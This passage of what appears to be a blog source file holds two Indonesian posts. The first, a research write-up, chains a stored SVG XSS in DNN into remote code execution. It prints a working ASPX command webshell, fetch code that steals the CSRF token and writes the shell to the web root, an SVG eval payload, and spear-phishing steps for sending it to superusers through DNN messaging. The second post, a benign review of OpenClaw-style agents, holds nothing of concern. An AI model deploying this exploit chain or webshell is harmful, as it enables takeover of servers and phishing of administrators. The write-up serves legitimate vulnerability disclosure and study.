<p>PoC di atas itu simpel, efisien... dan bener-bener nggak berguna kalo kita mau nunjukin dampak nyata dari XSS ini. Jadi mari kita bikin sesuatu yang lebih dari sekadar "alert(1)".</p>

<h2>Hi, my name is RCE!</h2>
<p>Sambil meriksa apa aja yang bisa dilakuin power user di aplikasinya, kita kesandung (secara dramatis) di endpoint <code>/API/personaBar/ConfigConsole/UpdateConfigFile</code>. Dari situ, ide awal kita adalah nyuri encryption key dari file config DNN/IIS pake outbound request ke server jahat kita, lalu pake itu buat ngenkripsi payload jahat dan nyimpennya di cookie DNN kayak zaman dulu.</p>
<p>Ngeliat fakta kalo nulis ide itu aja udah bikin capek, saya putusin buat nyederhanain idenya: "Gimana kalo saya nulis backdoor ASPX baru langsung di root DNN aja?".</p>
<p>Ternyata kalian beneran bisa ngelakuin ini lewat request simpel berikut:</p>
<pre><code>POST /API/personaBar/ConfigConsole/UpdateConfigFile HTTP/1.1
Host: latest.dnndev.me
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:147.0) Gecko/20100101 Firefox/147.0
Content-Type: application/x-www-form-urlencoded
RequestVerificationToken: beJtsIzEHK-1u8xXB9QdnesfY8GcN8qEyX8dZUzQNe9clY-al1NTDzNuLJs4bKCFar42FI2-zs0Hxyfj0
Content-Length: 35
Origin: http://latest.dnndev.me
Cookie: ***TRUNCATED***

fileName=test.aspx&amp;fileContent=aaaa</code></pre>
<p>Nah, sekarang buat bagian yang nggak terlalu simpel: ngonversi HTTP request jadi JS payload.</p>
<p>Kita mutusin buat pake "fetch" bikin request dari browser, dan kita juga ngerakit backdoor yang valid buat dimasukin ke dalam file ASPX-nya.</p>
<pre><code>aspx_payload = \`&lt;%@ Page Language="C#" Debug="true" Trace="false" %&gt;
&lt;%@ Import Namespace="System.Diagnostics" %&gt;
&lt;%@ Import Namespace="System.IO"%&gt;
&lt;%@ Import Namespace="System.Web"%&gt;

Command: &lt;%= "cmd.exe /c " + Request.Url.Query.Split('?')[1] %&gt;

&lt;%
ProcessStartInfo pi = new ProcessStartInfo
{
    FileName = "cmd.exe",
    Arguments = "/c" + HttpUtility.UrlDecode(Request.Url.Query.Split('?')[1]),
    RedirectStandardOutput = true,
    RedirectStandardError = true,
    UseShellExecute = false,
    CreateNoWindow = true
};

Process p = new Process { StartInfo = pi };
p.Start();
StreamReader read = p.StandardOutput;
string s = read.ReadToEnd();
read.Close();
%&gt;
&lt;%= s %&gt;\`

async function get_token() {
	resp = await fetch("/").then(response =&gt; {
		return response.text().then((text) =&gt; {return text;});
	});
	token = resp.split('name="__RequestVerificationToken" type="hidden" value="')[1].split('" /&gt;')[0];
	return token;
}

async function create_aspx() {
	token = await get_token();
	await fetch(
		"/API/personaBar/ConfigConsole/UpdateConfigFile", {
			method : "POST",
			headers: {
				'Content-Type': 'application/x-www-form-urlencoded',
				'RequestVerificationToken': token,
			},
			body: new URLSearchParams({fileName : "test.aspx",
				fileContent : aspx_payload})
		}
	);
}

create_aspx();</code></pre>
<p><em>Note: Kebanyakan solusi AV mungkin bakal nangkep backdoor ASPX ini. Tujuan kita kan ngebuktiin kalo RCE itu mungkin dilakukan, bukan nge-bypass semua security pihak ke-3 di luar DNN.</em></p>
<p>Di belakang layar, ngirim request berikut bakal nge-trigger nulis file:</p>
<pre><code>POST /API/personaBar/ConfigConsole/UpdateConfigFile HTTP/1.1
Host: latest.dnndev.me
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:147.0) Gecko/20100101 Firefox/147.0
Accept: */*
Referer: http://latest.dnndev.me/Portals/0/Users/002/02/2/xss1_rce.svg?ver=jyfg_za37ykDi31d42JOeA%3d%3d
Content-Type: application/x-www-form-urlencoded
RequestVerificationToken: beJtsIzEHK-1u8xXB9QdnesfY8GcN8qEyX8dZUzQNe9clY-al1NTDzNuLJs4bKCFar42FI2-zs0Hxyfj0
Content-Length: 966
Origin: http://latest.dnndev.me
Connection: keep-alive
Cookie: ***TRUNCATED***

fileName=test.aspx&amp;fileContent=%3C%25%40+Page+Language%3D%22C%23%22+Debug%3D...</code></pre>

<h2>Combining XSS and RCE</h2>
<p><img src="assets/blog/dnn/something-different.jpg" alt="Something Different" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Berbekal payload JavaScript di tangan, kita sekarang kudu ngonversi itu jadi SVG buat di-upload. Menurut saya, cara paling simpel buat ngecegah error aneh pas escaping/parsing adalah dengan base64 encode payload-nya, dan pas dieksekusi, di-decode lalu dioper ke fungsi <code>eval</code> (kita bakal gila-gilaan, jadi nggak perlu ngoding aman 😎).</p>
<p>Hasil akhir SVG-nya kira-kira begini:</p>
<pre><code>&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;
&lt;a href="javascript:eval(atob('YXNweF9wYXlsb2Fk...'))"&gt;
&lt;text x="40" y="350" font-size="10em" class="heavy"&gt;Click me!&lt;/text&gt;
&lt;/a&gt;
&lt;/svg&gt;</code></pre>
<p>Begitu terupload, kita bisa lanjut buka SVG jahat itu di browser (kalo pake IE atau NetScape Navigator, fetch-nya nggak bakal jalan, tapi kalian mungkin punya masalah lebih gede yang harus dipusingin):</p>
<p><img src="assets/blog/dnn/viewing-the-svg-a-href.png" alt="Viewing SVG" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Kayak XSS sebelumnya, buat nge-trigger JS-nya kita harus ngeklik teks "Click me!". Tapi sekarang, bukannya dapet "alert", sesuatu yang lebih ngeri bakal terjadi.</p>
<p>Kalo kita cek network traffic-nya, browser korban bakal manggil endpoint <code>/API/personaBar/ConfigConsole/UpdateConfigFile</code>.</p>
<p><img src="assets/blog/dnn/triggering-the-xss-fetch.png" alt="Trigger Fetch" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Dan, kalo semua berjalan lancar, kita bisa mengeksekusi sistem commands secara bebas lewat backdoor yang baru aja dibuat di <code>http://latest.dnndev.me/test.aspx</code> (Jujur, sejam saya mikir nama "test.aspx" itu kependekan dari Tactical Execution Shell Test ASPX 😜):</p>
<p><img src="assets/blog/dnn/rce.png" alt="RCE Exec" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>An ode to red teaming</h2>
<h2>Optimizing for high clickthrough rate</h2>
<p><img src="assets/blog/dnn/click-through-rate.jpg" alt="Click Through Rate" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Oke, oke, saya denger keluhan batin kalian: "Siapa juga orang waras yang mau ngeklik teks gede mencurigakan tulisan 'Click me!'?". Apalagi ada tanda serunya, udah pasti gak bener kan.</p>
<p>Terus gimana? Nyerah atau coba lagi?</p>
<p>Kita milih buat nyoba lagi, dengan gaya Red Team. Cara paling sederhana adalah inget kalo kita lagi pake SVG, yang mana itu adalah Scalable Vector <em>Graphics</em>, fokus di Graphic-nya. Jadi kenapa nggak ganti aja teks "Click me" pake gambar beneran, misal halaman login DNN atau halaman error, pake elemen <code>&lt;img&gt;</code> atau <code>&lt;image&gt;</code> di dalam SVG-nya?</p>
<p>Payload SVG barunya kayak gini:</p>
<pre><code>&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;
&lt;a href="javascript:***PAYLOAD***"&gt;
&lt;image href="data:image/jpeg;charset=utf-8;base64,***BASE64_IMAGE***&gt;&lt;/image&gt;
&lt;/a&gt;
&lt;/svg&gt;</code></pre>
<p><em>Note: Buat tambahan kustomisasi, kalian bisa pake atribut "width" dan "height" buat nyesuaiin ukuran gambar.</em></p>

<h2>Now we phishing with spears</h2>
<p>Sip, SVG meyakinkan udah dapet, plan kuasai dunia udah mateng, sekarang kita cuma butuh klikannya.</p>
<p>Walopun ngirim email ke admin pake akun Gmail mungkin bisa aja, kita nggak tau apakah user itu lagi login atau nggak pas ngeklik SVG-nya (+ masalah lain). Jadi, kenapa nggak kita gunain fitur messaging bawaan DNN aja sebagai vektor buat ngirim SVG ke power user?</p>
<p>Secara default, kita bisa aja barbar ngirim URL-nya langsung di body message. Tapi kalo kita mau keliatan pinter, kita bisa nginspect kode frontend-nya dan nemuin <em>hidden file attachment field</em>.</p>
<p><img src="assets/blog/dnn/original-non-altered-message.png" alt="Original Message" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Karena udah ketemu, minimal ada 2 cara buat nyisipin file upload kita ke pesan DNN:</p>

<h2>1. Modifying the JS at runtime</h2>
<p>Kalo kita cek file "Resources/Shared/Components/ComposeMessage/ComposeMessage.js", kita bakal liat syarat <code>opt.showAttachments == true</code> supaya field "Attachment(s)" muncul. Kalian bisa lakuin ini macem-macem, tapi paling gampang taro <em>breakpoint</em> di line 20 pake DevTools JS debugger.</p>
<p><img src="assets/blog/dnn/breakpoint-on-compose-message.png" alt="Breakpoint" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Pas ngereload halaman, loading bakal berenti kena breakpoint. Dari situ, eksekusi statement <code>opt.showAttachments = true</code> di Console JS buat menuhin kondisi if.</p>
<p><img src="assets/blog/dnn/opt-showattachments.png" alt="Show Attachments" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Sekarang lanjutin jalan lamannya. Pas mencet "Compose New Message", kalian bakal disambut dengan indahnya field "Attachment(s)" yang akhirnya kelihatan, siap dipake upload file.</p>
<p><img src="assets/blog/dnn/result.png" alt="Result" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><img src="assets/blog/dnn/send-message.png" alt="Send Message" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>2. Direct HTTP Requests</h2>
<p>Kalo modif frontend bukan gaya kalian, tenang!</p>
<p>Kalian cuma butuh 2 request HTTP: satu buat nge-upload SVG (dapet file id) dan satu lagi buat ngirim pesan nyertain file itu.</p>

<p><strong>Request 1 - upload SVG:</strong></p>
<pre><code>POST /API/CoreMessaging/FileUpload/UploadFile HTTP/1.1
Host: latest.dnndev.me
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:147.0) Gecko/20100101 Firefox/147.0
ModuleId: 378
TabId: 31
RequestVerificationToken: DASQ716uoVLACDWLmqqAeMFMpSwxSyaWHfj_nAATu0PcmH_ByR7_DNo6W8op_AyxdqomJtIRoZNLYQE30
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=----geckoformboundary1c3e126826927bbf3e5c2b8340862f11
Content-Length: 2125
Origin: http://latest.dnndev.me
Referer: http://latest.dnndev.me/Activity-Feed/Messages/UserId/2
Cookie: ***TRUNCATED***

------geckoformboundary1c3e126826927bbf3e5c2b8340862f11
Content-Disposition: form-data; name="files[]"; filename="xss1_rce.svg"
Content-Type: image/svg+xml

&lt;svg xmlns="http://www.w3.org/2000/svg"&gt;&lt;a href="javascript:eval(atob('...'))"&gt;&lt;text x="40" y="350" font-size="10em" class="heavy"&gt;Click me!&lt;/text&gt;&lt;/a&gt;&lt;/svg&gt;
------geckoformboundary1c3e126826927bbf3e5c2b8340862f11--</code></pre>

<p><strong>Response 1 - upload SVG:</strong></p>
<pre><code>HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8

[{"success":true,"name":"xss1_rce.svg","extension":"svg","type":"application/octet-stream","size":1903,"progress":"1.0","url":"/Portals/0/Users/002/02/2/xss1_rce.svg?ver=jyfg_za37ykDi31d42JOeA%3d%3d","thumbnail_url":"/icons/sigma/File_32x32_Standard.png","message":"success","id":116}]</code></pre>
<p>Dari respons itu kita liat file-nya dapet "id" 116. Nah, masukin aja id ini ke parameter "fileIds".</p>

<p><strong>Request 2 - send message:</strong></p>
<pre><code>POST /API/InternalServices/MessagingService/Create HTTP/1.1
Host: latest.dnndev.me
Content-Type: application/json

{"subject":"XSS%20to%20RCE","body":"If%20Superuser%20clicks%20the%20XSS%2C%20a%20ASPX%20file%20will%20be%20written%20on%20the%20server.","roleIds":"[]","userIds":"[\"1\"]","fileIds":"[116]"}</code></pre>

<p>Hasil akhirnya, SuperUser bakal nerima pesan ngandung SVG mematikan kita jadi attachment kayak begini:</p>
<p><img src="assets/blog/dnn/receive-message.png" alt="Receive Message" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p><em>Note: Tentu aja kalian perlu muter otak nulis pesan yang lebih meyakinkan biar korban kepancing.</em><br><em>Note 2: Buat nge-trigger XSS ini, butuh 2 klik: satu buat ngebuka attachment SVG di browser, satu klik lagi di gambarnya buat ngejalanin payload JS-nya.</em></p>

<h2>It ain’t over ‘till we NT Authority\System</h2>
<p>Saya bakal lewatin bagian ngasih tau kalo karena ini OS Windows, dan service account-nya jalan di <code>iis apppool\</code>, kalian bisa nyerang pake <em>Potato exploit</em> buat eskalasi langsung ke NT Authority\System pake token SeImpersonatePrivilege... eh tunggu, saya barusan aja ngasih tau.</p>
<p>Tapi serius, nggak ada panduan langkah demi langkah buat eskalasi ke System di sini karena itu di luar cakupan aplikasi.</p>
<p><img src="assets/blog/dnn/potato.jpg" alt="Potato Exploit" style="width:100%;border-radius:8px;margin:16px 0;"></p>

<h2>The usual unusual conclusions</h2>
<p>Akhir yang cukup eksplosif ya (tergantung seberapa kuat kalian tahan pedes)! Tapi keseruannya nggak berhenti di situ, nantikan pos non-standar kita berikutnya.</p>
<p>Seperti biasa, di bagian ini saya nyempetin makasih sama orang-orang yang ngebantu riset saya, tapi karena saya nggak selinglung itu buat ngucapin makasih ke diri sendiri, saya dedikasikan ini buat orang-orang di balik layar yang ngejadiin blog ini nyata. Makasih Andra Zaharia &amp; George Stoica.</p>
<p>Tetap waspada, tetap aman, hack the planet (selama kalian punya izin dari planetnya), dan pada momen nge-bomb ini, saatnya kita akhiri. Makasih banyak udah baca. Selamat malam!</p>
`,

    5: `<h2>OpenClaw untuk normies</h2>
<p>Jika mengikuti perkembangan terkait AI, pasti nama <a href="https://openclaw.ai/" target="_blank" rel="noopener noreferrer">OpenClaw</a> (fka Moltbot fka Clawdbot) sudah tidak asing lagi. Bahkan beberapa penyedia inference seperti Kimi (Moonshot) dan MiniMax Agent (MiniMax) menyediakan &ldquo;OpenClaw as a Service&rdquo; untuk mereka yang membutuhkan layanan seperti OpenClaw tanpa perlu mengatur sendiri.</p>
<p><img src="assets/blog/openclaw-1.jpeg" alt="OpenClaw" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Pertanyaannya adalah, apakah <em>hype</em> nya OpenClaw sebanding dengan apa yang ditawarkan oleh aplikasi OpenClaw itu sendiri?</p>
<h2>Menghadapi Amnesia</h2>
<p>Jika terbiasa menggunakan &ldquo;layanan AI&rdquo; seperti ChatGPT nya OpenAI atau Claude nya Anthropic, pasti sudah familiar dengan bagian &ldquo;sesi&rdquo; yang biasanya berada di pojok kiri. Untuk beberapa orang, sesi tidaklah begitu penting. Dan bisa saja hanya dianggap sebatas &ldquo;riwayat percakapan&rdquo;. Untuk beberapa orang lainnya yang menggunakan layanan AI lebih serius, sesi adalah hal yang sangat penting. Pertama, sesi berkaitan dengan konteks dan konteks adalah salah satu hal yang terpenting dalam &ldquo;prompting&rdquo;.</p>
<p>Bayangkan, jika 1 sesi membahas Bumi bulat/datar; cara memasak omurice, apakah one piece nyata dan tutorial menjalankan cluster kubernetes, AI pasti akan kesulitan. Bahkan manusia juga akan pusing jika jam 3 pagi dihadapkan dengan 4 topik tadi dalam waktu yang sama.</p>
<p>Terlebih, konteks itu terbatas. Seperti, kita tidak bisa memberikan keseluruhan isi buku RPUL edisi 1995-2026 lalu berharap si AI memberikan jawaban untuk pertanyaan &ldquo;siapa dalang pembunuhan mun&mdash;&rdquo; tanpa berhalusinasi. In fact, bahkan pertanyaan besar kemungkinan akan gagal terkirim duluan.</p>
<p>Karena keterbatasan konteks ini (context window), satu topik untuk satu sesi sangat direkomendasikan (untuk sekarang) selain untuk menghindari halusinasi juga untuk menghemat penggunaan.</p>
<p>Masalahnya, setiap kali membuat sesi, AI akan mulai fresh.</p>
<p>Pernah bilang &ldquo;jangan panggil saya mas&rdquo; lalu yakin si AI akan mengingat itu dan tidak mengulangi kesalahan yang sama? Jangan berharap. OpenClaw memiliki konsep <code>MEMORY.md</code> yang intinya menyimpan segala hal yang seharusnya disimpan, berdasarkan trigger tertentu. Jika kita bertanya &ldquo;apakah hari ini hujan&rdquo; dan si AI memiliki &ldquo;ingatan&rdquo; bahwasannya kita berada di Jakarta, jawaban yang diberikan akan lebih relevan alih-alih berhalusinasi/berasumsi malah memberikan informasi cuaca dari thailand hanya karena kita menggunakan VPN.</p>
<p>Hal yang paling membantu adalah di preferensi. Misal, tentang membuat kode menggunakan 2 spasi alih-alih 4, menggunakan database random dari 2009 alih-alih berasumsi menggunakan MySQL, dan semacamnya. Jadi, sebelum memberikan &ldquo;jawaban&rdquo;, si AI akan &ldquo;sebentar gw cek sesuatu dulu sebelum menjawab&rdquo;, memutuskan apakah ada yang harus diambil dari memory ataupun menyimpannya, dan semacamnya.</p>
<p><img src="assets/blog/openclaw-2.png" alt="Memory system" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Per hari ini, beberapa layanan AI sudah menawarkan fitur memory meskipun masih basic. Scope dari memory pun cukup penting karena seperti kita tidak ingin menggunakan memory untuk project X di project Y. Terkadang saya merasa geli saat Claude menyebut saya &ldquo;good boy&rdquo; hanya karena di suatu sesi di project random Claude perlu mengingat itu dan bro berpikir bahwa sebutan itu berlaku di semua sesi ataupun project.</p>
<h2>Memberikan Kepribadian</h2>
<p>Per hari ini saya memiliki 3 agent yang masing-masing memiliki kepribadian tertentu dengan spesialisasi tertentu.</p>
<p>Ingat, dalam AI, konteks adalah hal yang penting.</p>
<p><img src="assets/blog/openclaw-3.png" alt="Agent setup" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Agent (selebihnya saya akan menggunakan kata agent alih-alih AI untuk beberapa kasus tertentu) saya kelola adalah yang expert dalam project management; frontend development dan software engineering. Ingat lagi, karena context window itu terbatas, kita perlu merancang &ldquo;prompt&rdquo; sebaik, sejelas, dan seramping mungkin.</p>
<p>Kepribadian masing-masing agent cukup beragam. Misal, kepribadian PM adalah jelas dan mendetail dalam komunikasi. Sedangkan untuk yang coding, kita hanya peduli dengan output dan semacamnya. Selain untuk menghemat biaya (sekali lagi) ini juga berguna untuk komunikasi antar agent (agent-to-agent) agar lebih efektif. Kedua agent prefer berkomunikasi dalam leetspeak atau JSON? Go ahead.</p>
<p>Per hari ini, layanan penyedia AI masih terbatas dalam penggunaan fitur ini. ChatGPT memiliki &ldquo;pengaturan Personalization&rdquo; dan juga builder (iirc) sedangkan Claude sibuk dengan dunianya sendiri seperti biasa. Beberapa tidak terlalu memusingkan bagaimana agent harus berkomunikasi dengan manusia, tapi untuk beberapa yang lain, ini cukup penting. Pernah &ldquo;You&rsquo;re absolutely right&rdquo; ataupun di spam emoji? Nah, kepribadian berperan.</p>
<h2>Menjadi Proaktif</h2>
<p>AI, sampai hari ini, relatif pasif. Kita bertanya, AI menjawab. Pertanyaan selesai, maka selesai.</p>
<p>Bayangkan kondisi seperti ini: kita ingin membuat video tentang review Macbook Neo terbaru. Bagian yang cukup memakan waktu? Riset! Nah, konsep agent disini mulai berperan. Agent pada dasarnya adalah AI yang proaktif. Misal, kita delegasi beberapa pekerjaan ke AI untuk:</p>
<ul>
<li>Mencari informasi relevan terkait Macbook Neo</li>
<li>Transkrip beberapa video yang relevan</li>
<li>Terjemahkan dari hasil transkrip tersebut</li>
<li>Mencari media lain sebagai pelengkap video</li>
</ul>
<p>Dan jika 4 agent yang masing-masing diberikan tugas tersebut selesai, kita bisa memeriksa dan menggunakannya jika sudah siap.</p>
<p>Terkejut jika AI bukan hanya membuat teks acak ataupun menghasilkan gambar hasil jiplakan?</p>
<p>Selain itu, bisa juga untuk mengautomatisasi pekerjaan-pekerjaan yang sifatnya berulang. Rekomendasi 5 tulisan yang ingin dibaca besok pagi? Laporan harian kerugian portfolio? Dan semacamnya! Di beberapa kasus, bahkan kita bisa buat si AI ini &ldquo;berkembang&rdquo; sendiri berdasarkan memory yang dia miliki, karena, mengapa tidak?</p>
<p>Aktivitas pagi saya sering kali dimulai dengan memeriksa portfolio kripto, email dan linear. Tapi sekarang saya sudah tidak melakukannya karena saya sudah tidak peduli haha bercanda.</p>
<p><img src="assets/blog/openclaw-4.png" alt="Proactive agent" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Oh, saya sedang mengajarkan si agent untuk order kopken setiap pagi + input otp dari email untuk 3ds (pembayaran kopken), tapi sepertinya cukup sulit dilakukan di lingkungan Apple&hellip;</p>
<h2>OpenClaw adalah agent dengan akses komputer</h2>
<p>Di banyak kasus, penggunaan OpenClaw tidak dibutuhkan.</p>
<p>Khususnya bila menggunakan AI hanya untuk mendapatkan jawaban instan, ataupun menggunakan apapun yang Anthropic tawarkan ke Claude.</p>
<p>Tapi jika ingin menggunakan AI lebih dari sekadar itu, fitur yang ditawarkan dari OpenClaw sangat membantu: dengan menjadikan AI sebagai agent dan memberikan mereka akses ke komputer.</p>
<p>Inilah salah satu alasan mengapa orang-orang menyandingkan OpenClaw dengan Mac Mini.</p>
<h3>Studi kasus: migrasi arsip</h3>
<p>Karena judul dari tulisan ini untuk &ldquo;normies&rdquo;, mari kesampingkan contoh penggunaan untuk kasus tertentu seperti coding. Di minggu ini saya ingin memindahkan arsip pribadi saya sekitar 250 entries dari ArchiveBox saya ke Anytype. Arsip ini cukup sederhana, pada dasarnya hanyalah seperti Web Archive namun pribadi yang berisi tautan-tautan yang saya kumpulan dari Februari 2024 kemarin.</p>
<p>Gambarannya, jika dilakukan secara manual:</p>
<ul>
<li>Export snapshot dari ArchiveBox</li>
<li>Buat entry di Anytype: judul + konten + url</li>
<li>Reformatting (jika harus) karena anytype menggunakan Markdown</li>
<li>Ulang</li>
</ul>
<p>Pekerjaan yang sangat repetitif. Dan lagi, tidak ada fitur export di ArchiveBox setidaknya di versi yang saya gunakan.</p>
<p>Sepertinya menjadi kasus yang relevan untuk penggunaan agent!</p>
<p>Disini saya menggunakan <a href="https://hermes-agent.nousresearch.com/" target="_blank" rel="noopener noreferrer">Hermes Agent</a>, ini adalah alternatif dari OpenClaw. OpenClaw itu aplikasi yang besar dan <em>feature-rich</em>, dan saya pribadi jika melihat codebase dan fitur-fitur nya butuh waktu yang lebih lama untuk dapat memahami keseluruhan sistemnya.</p>
<p>Saya sudah setup skill agar agent saya dapat berkomunikasi dengan instance anytype saya, jadi seharusnya proses migrasi ini tidak terlalu sulit. Waktunya prompting:</p>
<blockquote>
<p>help me to create a page on anytype based on my bookmarks:</p>
<ul>
<li>the page title is the bookmark title</li>
<li>the content is the FULL content of the bookmarked page</li>
<li>spawn multiple agents to make the process faster</li>
<li>spawn one agent to monitor the progress: create a &ldquo;Task&rdquo; page in anytype that tracks the progress, add the task when the process starts, and check it when it&rsquo;s done</li>
<li>track any errors if any, try again at least 3 times, if you give up, write the error for that bookmark</li>
</ul>
</blockquote>
<p>Dan waktunya let&rsquo;s go!</p>
<p><img src="assets/blog/openclaw-5.jpeg" alt="Agent working" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Notice dibagian &ldquo;💭&rdquo; dan &ldquo;delegating 6 tasks&rdquo;, itu adalah penggunaan subagent. Proses migrasi ini akan lebih cepat diselesaikan jika dilakukan oleh banyak agent, kan? Terlebih tidak ada task yang bersifat <em>blocking</em> juga. Let&rsquo;s check.</p>
<p><img src="assets/blog/openclaw-6.jpeg" alt="Agent result" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>violet adalah nama agent saya, disitu terlihat bahwa page berjenis Task berhasil terbuat dan berhasil melakukan sesuatu.</p>
<p>Jika melihat salah satu <a href="https://any.coop/A8tiwMJcUqVphTNAYYmGMBiAhbAQhTF98WrSktX6RHGjD7C5/wire-guard-endpoint-discovery-and-nat-traversal-using-dns-sd" target="_blank" rel="noopener noreferrer">hasilnya</a>, full content berhasil ter-import tapi ada missing di images. Dan juga, halaman yang cukup panjang seperti &ldquo;The Art of Unix Programming&rdquo; yang berisi ~1.1M karakter hanya ter-import sebagian dengan catatan kaki:</p>
<blockquote>
<p>Note: This is a partial content of &lsquo;The Art of Unix Programming&rsquo;. The full content is too large to store in a single Anytype page. The complete book (~1.1M characters) can be accessed at the original archive URL: https://archive.r1lz.club/archive/...</p>
</blockquote>
<p>Tapi tidak apa-apa, itu untuk tugas lainnya seperti mengubahnya menjadi PDF atau semacamnya lol poor agent.</p>
<p>Per tulisan ini diterbitkan, berikut progress yang sudah dilakukan oleh agents:</p>
<p><img src="assets/blog/openclaw-7.png" alt="Migration result" style="width:100%;border-radius:8px;margin:16px 0;"></p>
<p>Saya bukan penggemar emojis tapi terlihat bagus juga haha. Dan karena somehow emoji yang dipilih cukup relevan, saya rasa bisa digunakan sebagai filter by category?</p>
<h2>Kesimpulan</h2>
<p>Saya membuat tulisan ini untuk menjawab status-status yang lewat di feed saya terkait response terhadap hype nya OpenClaw. Yang sebenarnya jawabannya sama seperti jawaban untuk apapun yang didasari hype.</p>
<p>Sebelum ada sistem OpenClaw ini, banyak pekerjaan repetitif yang sering saya lakukan yang pada akhirnya bisa di otomatisasi. Cocok juga untuk procrastinator yang bisa mendelegasikan sesuatu yang sekiranya membutuhkan komputer (termasuk migrasi ini yang sudah direncakan sejak 2025 haha).</p>
<p>Oooh untuk pengguna cron hardcore dengan bash script sebanyak 100+ baris, pada akhirnya kita bisa me-refactor bash script tersebut juga menjadi sesuatu yang lebih deklaratif dan natural!</p>
<p>Dan salah satu fitur yang paling penting dari sistem OpenClaw adalah &ldquo;Messaging Gateway&rdquo;, ini tentang berkomunikasi dengan agent melalui channel yang sudah ditentukan. Saya pribadi hanya setup email, itupun hanya untuk mengirim brief terkait &ldquo;what I did&rdquo;, &ldquo;what i learned&rdquo;, &ldquo;how can i be more helpful&rdquo; dari si agent ke email yang terhubung di HP saya.</p>
<p>Channel Matrix ada di setup tapi saya hanya menggunakannya di desktop dan khusus untuk coding. Dan itupun basic:</p>
<ul>
<li>4 agents: r1lz (supervisor), egis (ehm, untuk monitor kerjaan), violet (pm untuk Kepelet/project flo), intern (tukang coding)</li>
<li>egis dan violet monitor github issue, triaging and sort the issue</li>
<li>intern masih pasif, terlebih karena keterbatasan tools karena saya melakukan sandbox</li>
<li>egis paused since kerjaan banyak yang tidak menggunakan github issue</li>
<li>violet?</li>
</ul>
<p>Saya rasa pekerjaan violet cukup bagus, update terakhir doi membuat rancangan ini setelah diberikan akses ke github dan linear:</p>
<pre><code># Project Flo

*Strategic prioritization untuk development*

---

## Prioritization Framework

Menggunakan matrix **RICE** (Reach × Impact × Confidence / Effort):

- **Reach**: Berapa banyak user terpengaruh
- **Impact**: Seberapa besar nilai (3 = massive, 0.25 = minimal)
- **Confidence**: Data backing (100% = high evidence)
- **Effort**: Story points/staff month</code></pre>
<p>Dan saya rasa cukup solid? Meskipun saya tidak suka sprint dan pada akhirnya itu document untuk prompt si &ldquo;r1lz&rdquo; juga haha.</p>
<h2>Penutup</h2>
<p>Concern utama dari AI pada dasarnya adalah data. Baik data pribadi apalagi perusahaan.</p>
<p>Untuk masalah privasi, saya sudah memberikan concern untuk penggunaan yang saya inginkan. Project flo pada dasarnya open source juga.</p>
<p>Beberapa catatan keuangan yang saya analisa juga mostly public karena on-chain. Jika untuk yang terdapat informasi pribadi, saya sudah mencoba menggunakan &ldquo;local AI&rdquo; untuk strip PII (anonymized) terlebih dahulu (untuk proses transaksi-transaksi di Krom) dan somewhat work. Di mac bisa menggunakan <a href="https://jan.ai" target="_blank" rel="noopener noreferrer">Jan</a> dan untuk lightweight task seperti manipulasi pdf dan semacamnya cukup capable dengan model yang memiliki kemampuan pemanggilan tools dan vision.</p>
<p>&hellip;asal jangan diberikan task yang berat aja khususnya jika spec komputer nya medioker seperti saya.</p>
<p>Model dari AI inference provider (cloud) yang saya gunakan adalah MiniMax 2.5 via <a href="https://platform.minimax.io/subscribe/coding-plan" target="_blank" rel="noopener noreferrer">coding plan</a> nya (tidak ada fitur &ldquo;vision&rdquo;) dan belum pernah terkena limit. $10/bulan. Cukup capable untuk coding Swift dan Go tapi agak ngaco jika diajak mengobrol menggunakan bahasa Indonesia (mungkin karena coding plan nya?).</p>
<p>Untuk pekerjaan kantor menggunakan Claude (Pro) sebesar $20/bulan. Yaa sekitar 5 hari jatah beli kopi. Di re-imburse anyway karena pembayaran gak bisa pakai kartu dari ether.fi.</p>
<p>Total: $30/bulan.</p>
<p>Masih relatif sedikit jika dibandingkan dengan teman-teman lain yang bahkan sampai $100/bulan via Claude Max, meskipun di kondisi sekarang pengeluaran $30/bulan untuk AI bagi saya terasa seperti liability haha.</p>
`
};
